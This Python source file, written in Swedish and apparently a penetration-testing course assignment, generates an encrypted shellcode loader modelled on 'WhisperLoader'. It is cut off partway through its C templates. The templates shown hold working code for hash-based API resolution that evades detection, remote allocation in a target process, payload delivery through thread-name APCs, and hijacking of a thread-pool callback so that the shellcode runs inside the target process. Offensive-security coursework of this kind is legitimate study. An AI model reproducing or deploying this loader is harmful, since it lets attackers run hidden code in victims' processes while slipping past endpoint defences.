"""loaderforge — allt-i-ett-generator: krypterar shellcode och genererar ett
WhisperLoader-likt, modulariserat loader-projekt (C) varje körning.

Slutinlämningsuppgift: Programmering för penetrationstestare.

Körning:
    py loaderforge.py --in calc_x64.bin --key 0x1F2F3F --out-dir gen-loader
    py loaderforge.py --in payload.bin --cipher rc4 --out-dir gen-rc4
    py loaderforge.py --in payload.bin --key SECRET --cipher rc4

Flaggor:
  --in FIL        (obligatorisk) inputfil med rå shellcode
  --out-dir DIR   katalog för genererat projekt (default: generated-loader)
  --key VÄRDE     hex bytes vid 0x-prefix (t.ex. 0x1F2F3F) eller ASCII-sträng;
                  utelämnad -> slumpad 16-byte nyckel som skrivs ut
  --cipher        xor (default) | rc4
  --hash-alg      crc32 (default = referensens CRC-32B) | ror13
  --target        PROCESS (default: notepad.exe)

Fel (saknad/ogiltig --in, okänd flagga, tom payload) -> meddelande på
stderr, exit 1.
"""

import argparse
import os
import re
import sys
from pathlib import Path
from typing import Dict, List, Optional

from colorama import Fore, Style, init
import pyfiglet

MASK32 = 0xFFFFFFFF


# ---------------------------------------------------------------------------
# API-hashing (speglar WhisperLoader-referensens ApiStringHashing.c:
# standard CRC-32/ISO-HDLC, init 0xFFFFFFFF, poly 0xEDB88320, final ~).
# API-namn hashas case-sensitivt; modulnamn case-insensitivt —
# verifierade mot referensens konstanter: kernel32.dll -> 0x6AE69F02,
# ntdll.dll -> 0x84C05E40, NtOpenProcess -> 0xDBF381B5.
# ---------------------------------------------------------------------------

MODULE_NAMES = ("KERNEL32.DLL", "NTDLL.DLL", "KERNELBASE.DLL")

API_NAMES = (
    "NtOpenProcess", "NtOpenThread", "NtClose",
    "NtQuerySystemInformation", "NtQueryObject",
    "NtQueryInformationThread", "NtQueryInformationWorkerFactory",
    "NtDuplicateObject", "NtReadVirtualMemory",
    "NtQueueApcThread", "NtAlertThread", "NtSetInformationThread",
    "NtCreateEvent", "NtWaitForSingleObject", "NtSetIoCompletion",
    "NtCreateNamedPipeFile", "NtAlpcCreatePort", "NtCreateJobObject",
    "RtlFillMemory", "RtlMoveMemory", "RtlInitUnicodeString",
    "RtlAllocateHeap", "RtlFreeHeap",
    "TpAllocIoCompletion", "TpReleaseIoCompletion",
    "TpAllocAlpcCompletion", "TpReleaseAlpcCompletion",
    "TpAllocJobNotification", "TpReleaseJobNotification",
    "CreateToolhelp32Snapshot", "Process32FirstW", "Process32NextW",
    "GetProcessHeap", "VirtualAllocEx", "VirtualProtectEx", "VirtualFreeEx",
    "GetThreadDescription",
    "CreateProcessW", "Sleep",
)


def _fold(b: int) -> int:
    """Vik ASCII 'A'..'Z' till 'a'..'z' (bit 5), som HashIStringCrc32b*."""
    return b + 0x20 if 0x41 <= b <= 0x5A else b


def _crc32b_bytes(data: bytes, fold_case: bool) -> int:
    """CRC-32B-kärnan — rad för rad spegling av referensens C-loop."""
    h = 0xFFFFFFFF
    for b in data:
        if fold_case:
            b = _fold(b)
        h ^= b
        for _ in range(8):
            h = ((h >> 1) ^ (0xEDB88320 & (0 - (h & 1)))) & MASK32
    return (~h) & MASK32


def _ror13_bytes(data: bytes, fold_case: bool) -> int:
    """Klassisk ROR13: hash = ror32(hash, 13) + c per tecken."""
    h = 0
    for b in data:
        if fold_case:
            b = _fold(b)
        h = (((h >> 13) | (h << 19)) + b) & MASK32
    return h


def crc32(name: str) -> int:
    """CRC-32B, case-sensitivt (API-namn)."""
    return _crc32b_bytes(name.encode("latin-1"), False)


def crc32_i(name: str) -> int:
    """CRC-32B, case-insensitivt (modulnamn)."""
    return _crc32b_bytes(name.encode("latin-1"), True)


def ror13(name: str) -> int:
    """Klassisk ROR13, case-sensitivt (API-namn)."""
    return _ror13_bytes(name.encode("latin-1"), False)


def ror13_i(name: str) -> int:
    """Klassisk ROR13, case-insensitivt (modulnamn)."""
    return _ror13_bytes(name.encode("latin-1"), True)


_HASHERS = {"crc32": (crc32, crc32_i), "ror13": (ror13, ror13_i)}


def _token(name: str) -> str:
    """'NtOpenProcess' -> 'NTOPENPROCESS'; samma regel som referensens Crc32bHasher."""
    return re.sub(r"[^A-Za-z0-9]", "", name).upper()


def hash_defines(alg: str) -> str:
    """Formaterat #define-block för genererad api.h.

    Modulnamn -> case-insensitiva hashar, API-namn -> case-sensitiva.
    """
    if alg not in _HASHERS:
        raise ValueError(f"okänd hash-algoritm: {alg!r}")
    hash_fn, hash_i_fn = _HASHERS[alg]

    rows = [(n, hash_i_fn(n)) for n in MODULE_NAMES]
    rows += [(n, hash_fn(n)) for n in API_NAMES]
    tokens = [(_token(n), value) for n, value in rows]
    width = max(len(token) for token, _ in tokens)

    return "\n".join(
        f"#define API_HASH_{token:<{width}}  0x{value:08X}"
        for token, value in tokens
    )


# ---------------------------------------------------------------------------
# Chiffer: rolling XOR (samma grund som b ^ key-kontraktet i loader_test.py,
# generaliserat till flerbyte-nyckel) och RC4 — båda symmetriska.
# ---------------------------------------------------------------------------

def rolling_xor(data: bytes, key: bytes) -> bytes:
    """Rolling XOR: nyckeln upprepas, data[i] ^ key[i % len(key)]."""
    if not key:
        raise ValueError("nyckeln får inte vara tom")
    return bytes(b ^ key[i % len(key)] for i, b in enumerate(data))


def rc4(data: bytes, key: bytes) -> bytes:
    """RC4 (KSA följt av PRGA), ren stdlib."""
    if not key:
        raise ValueError("nyckeln får inte vara tom")

    sbox = list(range(256))
    j = 0
    for i in range(256):
        j = (j + sbox[i] + key[i % len(key)]) & 0xFF
        sbox[i], sbox[j] = sbox[j], sbox[i]

    out = bytearray(len(data))
    i = j = 0
    for n, b in enumerate(data):
        i = (i + 1) & 0xFF
        j = (j + sbox[i]) & 0xFF
        sbox[i], sbox[j] = sbox[j], sbox[i]
        out[n] = b ^ sbox[(sbox[i] + sbox[j]) & 0xFF]
    return bytes(out)


CIPHERS: Dict[str, object] = {"xor": rolling_xor, "rc4": rc4}


def parse_key(flag: Optional[str]) -> Optional[bytes]:
    """Parsar --key-värdet.

    None (flaggan utelämnad) -> None (anroparen slumpar nyckel).
    '0x1F2F3F' -> bytes([0x1F, 0x2F, 0x3F]) (hex bytes).
    'SECRET'   -> b'SECRET' (ASCII/UTF-8-sträng).
    """
    if flag is None:
        return None

    s = flag.strip()
    if s.lower().startswith("0x"):
        hexpart = s[2:].replace(" ", "").replace("_", "")
        if not hexpart or len(hexpart) % 2 != 0:
            raise ValueError("hex-nyckel måste ha jämnt antal hexsiffror (t.ex. 0x1F2F3F)")
        try:
            return bytes.fromhex(hexpart)
        except ValueError as exc:
            raise ValueError(f"ogiltig hex-nyckel: {exc}") from exc

    return s.encode("utf-8")


def encrypt_for(data: bytes, key: bytes, cipher: str) -> bytes:
    """Dispatchar på chiffernamnet ('xor' eller 'rc4')."""
    if cipher not in CIPHERS:
        raise ValueError(
            f"okänt chiffer: {cipher!r} (giltiga: {', '.join(sorted(CIPHERS))})"
        )
    return CIPHERS[cipher](data, key)


# ---------------------------------------------------------------------------
# C-templates: 12 filer som den genererade loadern består av. Impl-block
# markeras med sentinel-rader (// >>> IMPL:<namn> ... // <<< IMPL:<namn>)
# och builder sätter in exakt en variant per körning — ingen död kod.
# ---------------------------------------------------------------------------

TEMPLATES: Dict[str, str] = {}

TEMPLATES["main.c"] = r"""// loaderforge-genererad loader — main.c
// Orkestrering: speglar referensens Main.c-flöde men i en enda process och
// utan RWX (RW -> RX). Moduler: api (hash-resolver), payload (.text),
// crypto (dekryptering), inject (TNC + TP_DIRECT.Callback), mem (RW -> RX).
//
// Flöde:
//   1. Hash-resolvera alla WinAPI                       (api.c)
//   2. Proba Tpp*pCleanupGroupMemberVFuncs              (api.c)
//   3. Hitta target + TP_DIRECT.Callback                (inject.c)
//   4. Dekryptera payloaden ur .text                    (crypto.c, payload.c)
//   5. Komponera wrap-buffer [stub][payload][entry-ptr]
//   6. Allokera RW i target + leverera via TNC          (mem.c, inject.c)
//   7. Flip RW -> RX                                    (mem.c)
//   8. Hijacka Callback + utlös NtSetIoCompletion       (inject.c)

#include <windows.h>
#include "api.h"
#include "payload.h"
#include "crypto.h"
#include "inject.h"
#include "mem.h"

// Fallback när target inte kör: spawn + retries (en färsk process parkar sin
// TPP-worker inom ms; retries ger den tid att hinna parka alertabelt)
#define LT_SPAWN_RETRIES                    10
#define LT_SPAWN_WAIT_MS                    200

int wmain(VOID)
{
    TP_INJECT_TARGET Target  = { 0 };
    PBYTE            pPlain  = NULL;
    PBYTE            pWrapped = NULL;
    PVOID            pBase   = NULL;
    HANDLE           hHeap   = NULL;
    SIZE_T           cbWrapped = 0;
    BOOL             bTarget = FALSE;
    ULONG            uRetry  = 0;
    int              iExit   = -1;

    if (!ResolveApi())
        goto _END;

    if (!ProbeTppVFuncs())
        goto _END;

    bTarget = FindTpInjectTarget("{{TARGET_PROCESS}}", &Target);

    // Fallback: target kör inte — starta den och försök igen tills dess
    // TPP-worker parkat sig (FindTpInjectTarget kräver en parkad worker)
    if (!bTarget)
    {
        if (!SpawnTargetProcess("{{TARGET_PROCESS}}"))
            goto _END;

        for (uRetry = 0; uRetry < LT_SPAWN_RETRIES && !bTarget; uRetry++)
        {
            g_Api.pSleep(LT_SPAWN_WAIT_MS);
            bTarget = FindTpInjectTarget("{{TARGET_PROCESS}}", &Target);
        }
    }

    if (!bTarget)
        goto _END;

    hHeap = g_Api.pGetProcessHeap();

    // 4. Dekryptera payloaden ur .text till en lokal RW-buffer
    pPlain = (PBYTE)g_Api.pRtlAllocateHeap(hHeap, HEAP_ZERO_MEMORY, g_PayloadLen);
    pWrapped = (PBYTE)g_Api.pRtlAllocateHeap(hHeap, HEAP_ZERO_MEMORY,
        RESTORE_STUB_SIZE + g_PayloadLen + sizeof(ULONG_PTR));
    if (!pPlain || !pWrapped)
        goto _END;

    {{CIPHER_DECRYPT_FN}}(g_EncryptedPayload, g_PayloadLen,
                          g_PayloadKey, sizeof(g_PayloadKey), pPlain);

    // 5. Wrap-buffer: [restore-stubb][payload][8-byte entry-pekare som APC:n
    //    patchar in i TP_DIRECT.Callback]
    cbWrapped = RESTORE_STUB_SIZE + g_PayloadLen + sizeof(ULONG_PTR);
    EmitRestoreStub(pWrapped, Target.pOriginalCallback, Target.pTpDirectCallbackVA);
    g_Api.pRtlMoveMemory(pWrapped + RESTORE_STUB_SIZE, pPlain, g_PayloadLen);

    // 6. Allokera RW i target och leverera via Thread Name-Calling
    if (!AllocateRemoteBuffer(Target.hProcess, cbWrapped, &pBase))
        goto _END;

    *(ULONG_PTR*)(pWrapped + RESTORE_STUB_SIZE + g_PayloadLen) =
        (ULONG_PTR)((PBYTE)pBase + RESTORE_STUB_ENTRY_OFFSET);

    if (!WriteMemoryViaThreadNameApc(Target.hProcess, Target.hThread, pBase, pWrapped, (ULONG)cbWrapped))
        goto _END;

    // 7. Flip RW -> RX (ingen RWX — detektions-förbättringen)
    if (!ProtectToExecutable(Target.hProcess, pBase, cbWrapped))
        goto _END;

    // 8. Hijacka TP_DIRECT.Callback och utlös komplettionspaketet
    if (!HijackTpDirectCallback(&Target, pBase, cbWrapped))
        goto _END;

    iExit = 0;

_END:
    if (pWrapped)
        g_Api.pRtlFreeHeap(hHeap, 0, pWrapped);
    if (pPlain)
        g_Api.pRtlFreeHeap(hHeap, 0, pPlain);
    // Payloadregionen i target lämnas: payloaden fortsätter köra där.
    CloseTpInjectTarget(&Target);
    return iExit;
}
"""

TEMPLATES["api.c"] = r"""// loaderforge-genererad loader — api.c
// Hash-resolver: PEB-walk (moduler) + export-tabell-walk (funktioner).
// Hash-implementationen sätts in av builder vid platshållaren nedan och
// speglar loaderforge.hasher exakt — annars löser loadern inga API:er.

#include "api.h"
#include <intrin.h>

// C4152: funktionspekare tilldelas PVOID-fält i API-tabellen och stub-callbacks
// casts till PVOID för APC-rutiner — medveten, standard inom maldev-kod.
#pragma warning(disable: 4152)

// ---------------------------------------------------------------------------
// PEB/LDR-offsets (x64)
// ---------------------------------------------------------------------------
#define OFF_PEB_LDR                         0x18
#define OFF_LDR_IN_LOAD_ORDER_MODULE_LIST   0x10
#define OFF_LDR_ENTRY_DLL_BASE              0x30
#define OFF_LDR_ENTRY_BASE_DLL_NAME         0x58

// ---------------------------------------------------------------------------
// Tpp*pCleanupGroupMemberVFuncs-offsets (x64 Win10/11, speglar referensens
// InternalStructures.h): CGM.VFuncs = 0x08; TP_IO.CGM = 0x00;
// TP_ALPC/TP_JOB.CGM = 0x48.
// ---------------------------------------------------------------------------
#define OFF_TP_IO_CGM_VFUNCS                0x08
#define OFF_TP_ALPC_CGM_VFUNCS              0x50
#define OFF_TP_JOB_CGM_VFUNCS               0x50

API_IMPORTS g_Api = { 0 };

PVOID g_pTppIopVFuncs   = NULL;
PVOID g_pTppAlpcpVFuncs = NULL;
PVOID g_pTppJobpVFuncs  = NULL;

static HMODULE g_hNtdll = NULL;

// >>> IMPL:crc32
// CRC-32B — rad för rad spegling av referensens ApiStringHashing.c
// (standard CRC-32/ISO-HDLC: init 0xFFFFFFFF, poly 0xEDB88320, final ~).
// Identisk med Python-sidans loaderforge.hasher.crc32 / crc32_i.
#define LT_CRC32B_INITIAL    0xFFFFFFFF
#define LT_CRC32B_POLYNOMIAL 0xEDB88320

UINT32 HashStringA(IN PCHAR pszString)
{
    UINT32 uHash = LT_CRC32B_INITIAL;
    SIZE_T i;
    INT    k;

    for (i = 0; pszString[i]; i++)
    {
        uHash ^= (UINT32)((BYTE)pszString[i]);
        for (k = 0; k < 8; k++)
            uHash = (uHash >> 1) ^ (LT_CRC32B_POLYNOMIAL & (0 - (uHash & 1)));
    }
    return ~uHash;
}

// Case-insensitiv, lågbyte per wchar (ASCII-modulnamn) — speglar HashIStringCrc32bW.
UINT32 HashBytesIW(IN PWCHAR pwszString, IN SIZE_T cchLen)
{
    UINT32 uHash = LT_CRC32B_INITIAL;
    BYTE   bChar;
    SIZE_T i;
    INT    k;

    for (i = 0; i < cchLen; i++)
    {
        bChar = (BYTE)(pwszString[i] & 0xFF);
        if (bChar >= 'A' && bChar <= 'Z')
            bChar += 0x20;
        uHash ^= bChar;
        for (k = 0; k < 8; k++)
            uHash = (uHash >> 1) ^ (LT_CRC32B_POLYNOMIAL & (0 - (uHash & 1)));
    }
    return ~uHash;
}
// <<< IMPL:crc32

// >>> IMPL:ror13
// Klassisk ROR13-hash: hash = ror32(hash, 13) + ord(c) per tecken.
// Identisk med Python-sidans loaderforge.hasher.ror13 / ror13_i.
UINT32 HashStringA(IN PCHAR pszString)
{
    UINT32 uHash = 0;
    SIZE_T i;

    for (i = 0; pszString[i]; i++)
        uHash = ((uHash >> 13) | (uHash << 19)) + (UINT32)((BYTE)pszString[i]);
    return uHash;
}

UINT32 HashBytesIW(IN PWCHAR pwszString, IN SIZE_T cchLen)
{
    UINT32 uHash = 0;
    BYTE   bChar;
    SIZE_T i;

    for (i = 0; i < cchLen; i++)
    {
        bChar = (BYTE)(pwszString[i] & 0xFF);
        if (bChar >= 'A' && bChar <= 'Z')
            bChar += 0x20;
        uHash = ((uHash >> 13) | (uHash << 19)) + bChar;
    }
    return uHash;
}
// <<< IMPL:ror13

{{HASH_IMPL}}

// ---------------------------------------------------------------------------
// PEB-walk: hitta modul via case-insensitiv hash av BaseDllName
// ---------------------------------------------------------------------------
static HMODULE FindModuleByHash(IN UINT32 uModuleHash)
{
    PBYTE       pPeb       = (PBYTE)__readgsqword(0x60);
    PBYTE       pLdr       = *(PBYTE*)(pPeb + OFF_PEB_LDR);
    PLIST_ENTRY pListHead  = (PLIST_ENTRY)(pLdr + OFF_LDR_IN_LOAD_ORDER_MODULE_LIST);
    PLIST_ENTRY pEntry     = pListHead->Flink;

    while (pEntry != pListHead)
    {
        PBYTE   pEntryBase = (PBYTE)pEntry;
        HMODULE hModule    = *(HMODULE*)(pEntryBase + OFF_LDR_ENTRY_DLL_BASE);
        USHORT  uNameLen   = *(USHORT*)(pEntryBase + OFF_LDR_ENTRY_BASE_DLL_NAME);
        PWSTR   pwszName   = *(PWSTR*)(pEntryBase + OFF_LDR_ENTRY_BASE_DLL_NAME + sizeof(ULONGLONG));

        if (hModule && pwszName && uNameLen)
        {
            if (HashBytesIW(pwszName, uNameLen / sizeof(WCHAR)) == uModuleHash)
                return hModule;
        }

        pEntry = pEntry->Flink;
    }

    return NULL;
}

// ---------------------------------------------------------------------------
// Export-tabell-walk: hitta export via case-sensitiv hash av exportnamnet
// ---------------------------------------------------------------------------
static PVOID FindExportByHash(IN HMODULE hModule, IN UINT32 uExportHash)
{
    PIMAGE_DOS_HEADER       pDos     = (PIMAGE_DOS_HEADER)hModule;
    PIMAGE_NT_HEADERS       pNt      = (PIMAGE_NT_HEADERS)((PBYTE)hModule + pDos->e_lfanew);
    DWORD                   dwExpRva = pNt->OptionalHeader.DataDirectory[IMAGE_DIRECTORY_ENTRY_EXPORT].VirtualAddress;
    DWORD                   dwExpLen = pNt->OptionalHeader.DataDirectory[IMAGE_DIRECTORY_ENTRY_EXPORT].Size;
    PIMAGE_EXPORT_DIRECTORY pExport  = NULL;
    PDWORD                  pdwNames = NULL;
    DWORD                   i        = 0;

    if (!dwExpRva)
        return NULL;

    pExport  = (PIMAGE_EXPORT_DIRECTORY)((PBYTE)hModule + dwExpRva);
    pdwNames = (PDWORD)((PBYTE)hModule + pExport->AddressOfNames);

    for (i = 0; i < pExport->NumberOfNames; i++)
    {
        PCHAR  pName    = (PCHAR)((PBYTE)hModule + pdwNames[i]);
        PWORD  pwOrd    = (PWORD)((PBYTE)hModule + pExport->AddressOfNameOrdinals);
        PDWORD pdwFuncs = (PDWORD)((PBYTE)hModule + pExport->AddressOfFunctions);

        if (HashStringA(pName) == uExportHash)
        {
            DWORD dwFnRva = pdwFuncs[pwOrd[i]];

            // Forwarder-vakt: en RVA inom exportkatalogen ar en forwarder-
            // strang ("MODUL.Funktion"), inte kod. Var API-uppsattning
            // undviker forwardade exports (se README); faila rent istallet
            // for att exekvera text som kod.
            if (dwFnRva >= dwExpRva && dwFnRva < dwExpRva + dwExpLen)
                return NULL;

            return (PVOID)((PBYTE)hModule + dwFnRva);
        }
    }

    return NULL;
}

// ---------------------------------------------------------------------------
// API-resolution
// ---------------------------------------------------------------------------
#define RESOLVE(MODULE, FIELD, HASH)                                        \
    do {                                                                    \
        g_Api.FIELD = FindExportByHash((MODULE), (HASH));                   \
        if (!g_Api.FIELD)                                                   \
            return FALSE;                                                   \
    } while (0)

BOOL ResolveApi(VOID)
{
    HMODULE hK32    = FindModuleByHash(API_HASH_KERNEL32DLL);
    HMODULE hNtdll  = FindModuleByHash(API_HASH_NTDLLDLL);
    HMODULE hKBase  = FindModuleByHash(API_HASH_KERNELBASEDLL);

    if (!hK32 || !hNtdll || !hKBase)
        return FALSE;

    // ntdll: process/tråd/handle
    RESOLVE(hNtdll, pNtOpenProcess,                   API_HASH_NTOPENPROCESS);
    RESOLVE(hNtdll, pNtOpenThread,                    API_HASH_NTOPENTHREAD);
    RESOLVE(hNtdll, pNtClose,                         API_HASH_NTCLOSE);
    RESOLVE(hNtdll, pNtDuplicateObject,               API_HASH_NTDUPLICATEOBJECT);
    // ntdll: systeminformation
    RESOLVE(hNtdll, pNtQuerySystemInformation,        API_HASH_NTQUERYSYSTEMINFORMATION);
    RESOLVE(hNtdll, pNtQueryObject,                   API_HASH_NTQUERYOBJECT);
    RESOLVE(hNtdll, pNtQueryInformationThread,        API_HASH_NTQUERYINFORMATIONTHREAD);
    RESOLVE(hNtdll, pNtQueryInformationWorkerFactory, API_HASH_NTQUERYINFORMATIONWORKERFACTORY);
    // ntdll: minne + APC-kedjor
    RESOLVE(hNtdll, pNtReadVirtualMemory,             API_HASH_NTREADVIRTUALMEMORY);
    RESOLVE(hNtdll, pNtQueueApcThread,                API_HASH_NTQUEUEAPCTHREAD);
    RESOLVE(hNtdll, pNtAlertThread,                   API_HASH_NTALERTTHREAD);
    RESOLVE(hNtdll, pNtSetInformationThread,          API_HASH_NTSETINFORMATIONTHREAD);
    // ntdll: synkronisering + trigger
    RESOLVE(hNtdll, pNtCreateEvent,                   API_HASH_NTCREATEEVENT);
    RESOLVE(hNtdll, pNtWaitForSingleObject,           API_HASH_NTWAITFORSINGLEOBJECT);
    RESOLVE(hNtdll, pNtSetIoCompletion,               API_HASH_NTSETIOCOMPLETION);
    // ntdll: VFuncs-probing-objekt
    RESOLVE(hNtdll, pNtCreateNamedPipeFile,           API_HASH_NTCREATENAMEDPIPEFILE);
    RESOLVE(hNtdll, pNtAlpcCreatePort,                API_HASH_NTALPCCREATEPORT);
    RESOLVE(hNtdll, pNtCreateJobObject,               API_HASH_NTCREATEJOBOBJECT);
    // ntdll: Rtl-hjälpare
    RESOLVE(hNtdll, pRtlFillMemory,                   API_HASH_RTLFILLMEMORY);
    RESOLVE(hNtdll, pRtlMoveMemory,                   API_HASH_RTLMOVEMEMORY);
    RESOLVE(hNtdll, pRtlInitUnicodeString,            API_HASH_RTLINITUNICODESTRING);
    // ntdll: heap — HeapAlloc/HeapFree är forwarders i kernel32 (se README)
    RESOLVE(hNtdll, pRtlAllocateHeap,                 API_HASH_RTLALLOCATEHEAP);
    RESOLVE(hNtdll, pRtlFreeHeap,                     API_HASH_RTLFREEHEAP);
    // ntdll: Tp-allokatorer
    RESOLVE(hNtdll, pTpAllocIoCompletion,             API_HASH_TPALLOCIOCOMPLETION);
    RESOLVE(hNtdll, pTpAllocAlpcCompletion,           API_HASH_TPALLOCALPCCOMPLETION);
    RESOLVE(hNtdll, pTpAllocJobNotification,          API_HASH_TPALLOCJOBNOTIFICATION);
    RESOLVE(hNtdll, pTpReleaseIoCompletion,           API_HASH_TPRELEASEIOCOMPLETION);
    RESOLVE(hNtdll, pTpReleaseAlpcCompletion,         API_HASH_TPRELEASEALPCCOMPLETION);
    RESOLVE(hNtdll, pTpReleaseJobNotification,        API_HASH_TPRELEASEJOBNOTIFICATION);
    // kernelbase: TNC APC-rutin (kernel32:en är en api-set-forwarder)
    RESOLVE(hKBase, pGetThreadDescription,            API_HASH_GETTHREADDESCRIPTION);
    // kernel32: process/tråd-enumeration
    RESOLVE(hK32,   pCreateToolhelp32Snapshot,        API_HASH_CREATETOOLHELP32SNAPSHOT);
    RESOLVE(hK32,   pProcess32FirstW,                 API_HASH_PROCESS32FIRSTW);
    RESOLVE(hK32,   pProcess32NextW,                  API_HASH_PROCESS32NEXTW);
    // kernel32: spawn av target + retry-paus (fallback när target inte kör)
    RESOLVE(hK32,   pCreateProcessW,                  API_HASH_CREATEPROCESSW);
    RESOLVE(hK32,   pSleep,                           API_HASH_SLEEP);
    // kernel32: heap-handle till RtlAllocateHeap/RtlFreeHeap (ntdll)
    RESOLVE(hK32,   pGetProcessHeap,                  API_HASH_GETPROCESSHEAP);
    // kernel32: fjärrminne (RW -> RX)
    RESOLVE(hK32,   pVirtualAllocEx,                  API_HASH_VIRTUALALLOCEX);
    RESOLVE(hK32,   pVirtualProtectEx,                API_HASH_VIRTUALPROTECTEX);
    RESOLVE(hK32,   pVirtualFreeEx,                   API_HASH_VIRTUALFREEEX);

    return TRUE;
}

#undef RESOLVE

// ---------------------------------------------------------------------------
// Tpp*pCleanupGroupMemberVFuncs-probing (speglar referensens
// TppVFuncsResolver.c): skapa en engångs-TP_*-instans i den egna processen,
// läs CleanupGroupMember.VFuncs (bygg-specifikt värde) och subtrahera
// ntdll-basen. Stub-callbacks anropas aldrig.
// ---------------------------------------------------------------------------

static VOID NTAPI StubIoCompletion(PTP_CALLBACK_INSTANCE Instance, PVOID Context,
                                   PVOID Overlapped, ULONG IoResult,
                                   ULONG_PTR NumberOfBytesTransferred, PTP_IO Io)
{
    UNREFERENCED_PARAMETER(Instance);
    UNREFERENCED_PARAMETER(Context);
    UNREFERENCED_PARAMETER(Overlapped);
    UNREFERENCED_PARAMETER(IoResult);
    UNREFERENCED_PARAMETER(NumberOfBytesTransferred);
    UNREFERENCED_PARAMETER(Io);
}

static VOID NTAPI StubAlpcCompletion(PTP_CALLBACK_INSTANCE Instance, PVOID Context, PVOID Alpc)
{
    UNREFERENCED_PARAMETER(Instance);
    UNREFERENCED_PARAMETER(Context);
    UNREFERENCED_PARAMETER(Alpc);
}

static VOID NTAPI StubJobNotification(PTP_CALLBACK_INSTANCE Instance, PVOID Context,
                                      HANDLE Job, ULONG JobNotification, ULONG_PTR Data)
{
    UNREFERENCED_PARAMETER(Instance);
    UNREFERENCED_PARAMETER(Context);
    UNREFERENCED_PARAMETER(Job);
    UNREFERENCED_PARAMETER(JobNotification);
    UNREFERENCED_PARAMETER(Data);
}

static DWORD ProbeIopVFuncsRva(VOID)
{
    HANDLE            hPipe         = NULL;
    PTP_IO            pTpIo         = NULL;
    PVOID             pVFuncs       = NULL;
    DWORD             dwRva         = 0;
    NTSTATUS          ntStatus;
    UNICODE_STRING    usPipeName;
    OBJECT_ATTRIBUTES ObjAttr;
    IO_STATUS_BLOCK   IoStatusBlock = { 0 };
    LARGE_INTEGER     liTimeout;

    g_Api.pRtlInitUnicodeString(&usPipeName, L"\\??\\pipe\\LT-TppProbe-IO");
    LT_INIT_OBJ_ATTR(&ObjAttr, &usPipeName, LT_OBJ_CASE_INSENSITIVE, NULL);
    liTimeout.QuadPart = -500000;   // 50 ms

    ntStatus = g_Api.pNtCreateNamedPipeFile(&hPipe,
        GENERIC_READ | GENERIC_WRITE | FILE_READ_ATTRIBUTES | FILE_WRITE_ATTRIBUTES,
        &ObjAttr, &IoStatusBlock,
        FILE_SHARE_READ | FILE_SHARE_WRITE,
        LT_FILE_CREATE,
        0,
        LT_FILE_PIPE_BYTE_STREAM_TYPE,
        LT_FILE_PIPE_BYTE_STREAM_MODE,
        LT_FILE_PIPE_QUEUE_OPERATION,
        1, 0, 0, &liTimeout);
    if (!NT_SUCCESS(ntStatus) || !hPipe)
        return 0;

    ntStatus = g_Api.pTpAllocIoCompletion(&pTpIo, hPipe, (PVOID)StubIoCompletion, NULL, NULL);
    if (!NT_SUCCESS(ntStatus) || !pTpIo)
        goto _END;

    pVFuncs = *(PVOID*)((PBYTE)pTpIo + OFF_TP_IO_CGM_VFUNCS);
    if (pVFuncs && (PBYTE)pVFuncs >= (PBYTE)g_hNtdll)
        dwRva = (DWORD)((PBYTE)pVFuncs - (PBYTE)g_hNtdll);

_END:
    if (pTpIo)
        g_Api.pTpReleaseIoCompletion(pTpIo);
    if (hPipe)
        g_Api.pNtClose(hPipe);
    return dwRva;
}

static DWORD ProbeAlpcpVFuncsRva(VOID)
{
    HANDLE            hPort   = NULL;
    PVOID             pTpAlpc = NULL;
    PVOID             pVFuncs = NULL;
    DWORD             dwRva   = 0;
    NTSTATUS          ntStatus;
    OBJECT_ATTRIBUTES ObjAttr;

    LT_INIT_OBJ_ATTR(&ObjAttr, NULL, 0, NULL);   // namnlös port

    ntStatus = g_Api.pNtAlpcCreatePort(&hPort, &ObjAttr, NULL);
    if (!NT_SUCCESS(ntStatus) || !hPort)
        return 0;

    ntStatus = g_Api.pTpAllocAlpcCompletion(&pTpAlpc, hPort, (PVOID)StubAlpcCompletion, NULL, NULL);
    if (!NT_SUCCESS(ntStatus) || !pTpAlpc)
        goto _END;

    pVFuncs = *(PVOID*)((PBYTE)pTpAlpc + OFF_TP_ALPC_CGM_VFUNCS);
    if (pVFuncs && (PBYTE)pVFuncs >= (PBYTE)g_hNtdll)
        dwRva = (DWORD)((PBYTE)pVFuncs - (PBYTE)g_hNtdll);

_END:
    if (pTpAlpc)
        g_Api.pTpReleaseAlpcCompletion(pTpAlpc);
    if (hPort)
        g_Api.pNtClose(hPort);
    return dwRva;
}

static DWORD ProbeJobpVFuncsRva(VOID)
{
    HANDLE            hJob   = NULL;
    PVOID             pTpJob = NULL;
    PVOID             pVFuncs = NULL;
    DWORD             dwRva  = 0;
    NTSTATUS          ntStatus;
    OBJECT_ATTRIBUTES ObjAttr;

    LT_INIT_OBJ_ATTR(&ObjAttr, NULL, 0, NULL);   // namnlöst job-objekt

    ntStatus = g_Api.pNtCreateJobObject(&hJob, JOB_OBJECT_ALL_ACCESS, &ObjAttr);
    if (!NT_SUCCESS(ntStatus) || !hJob)
        return 0;

    ntStatus = g_Api.pTpAllocJobNotification(&pTpJob, hJob, (PVOID)StubJobNotification, NULL, NULL);
    if (!NT_SUCCESS(ntStatus) || !pTpJob)
        goto _END;

    pVFuncs = *(PVOID*)((PBYTE)pTpJob + OFF_TP_JOB_CGM_VFUNCS);
    if (pVFuncs && (PBYTE)pVFuncs >= (PBYTE)g_hNtdll)
        dwRva = (DWORD)((PBYTE)pVFuncs - (PBYTE)g_hNtdll);

_END:
    if (pTpJob)
        g_Api.pTpReleaseJobNotification(pTpJob);
    if (hJob)
        g_Api.pNtClose(hJob);
    return dwRva;
}

BOOL ProbeTppVFuncs(VOID)
{
    DWORD dwIoRva   = 0;
    DWORD dwAlpcRva = 0;
    DWORD dwJobRva  = 0;

    g_hNtdll = FindModuleByHash(API_HASH_NTDLLDLL);
    if (!g_hNtdll)
        return FALSE;

    dwIoRva   = ProbeIopVFuncsRva();
    dwAlpcRva = ProbeAlpcpVFuncsRva();
    dwJobRva  = ProbeJobpVFuncsRva();

    if (!dwIoRva || !dwAlpcRva || !dwJobRva)
        return FALSE;

    g_pTppIopVFuncs   = (PVOID)((PBYTE)g_hNtdll + dwIoRva);
    g_pTppAlpcpVFuncs = (PVOID)((PBYTE)g_hNtdll + dwAlpcRva);
    g_pTppJobpVFuncs  = (PVOID)((PBYTE)g_hNtdll + dwJobRva);

    return TRUE;
}
"""

TEMPLATES["api.h"] = r"""// loaderforge-genererad loader — api.h
// API-lager: NT-typminiminimalistik, hash-konstanter och API-tabellen.
// Förbättring mot referensen: ALLA WinAPI-anrop resolv via hash
